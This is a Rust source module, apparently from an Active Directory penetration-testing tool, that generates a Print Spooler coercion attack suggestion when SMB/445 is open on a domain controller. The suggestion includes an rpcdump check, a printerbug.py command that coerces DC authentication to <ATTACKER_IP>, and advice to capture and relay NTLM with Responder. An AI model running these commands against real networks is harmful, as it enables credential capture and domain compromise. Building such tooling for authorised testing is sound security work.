use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // SMB/445 is reachable on the DC. This is a prerequisite for a Print Spooler
    // coercion, but it does not confirm the Spooler service is running - so this is
    // a lead to verify, not a confirmed HIGH finding.
    if result.spooler_exposed {
        suggestions.push(AttackSuggestion {
            id:       "spooler-coerce",
            title:    "SMB/445 reachable on DC - verify Print Spooler for coercion",
            severity: "MEDIUM",
            tool:     "impacket-rpcdump / printerbug.py",
            command:  format!(
                "# First confirm the Spooler service is actually running:\nimpacket-rpcdump {dc} | grep -i spoolss\n\
                 # Only if confirmed, coerce DC auth to attacker:\nprinterbug.py {domain}/user:pass {dc} <ATTACKER_IP>\n\
                 # Capture NTLM with Responder (combine with relay on no-signing networks)",
                dc = dc, domain = domain
            ),
            why:      "SMB/445 is reachable on the DC - a prerequisite for MS-RPRN coercion. The Spooler service itself is not verified; confirm with rpcdump before relying on this.".into(),
        });
    }
}
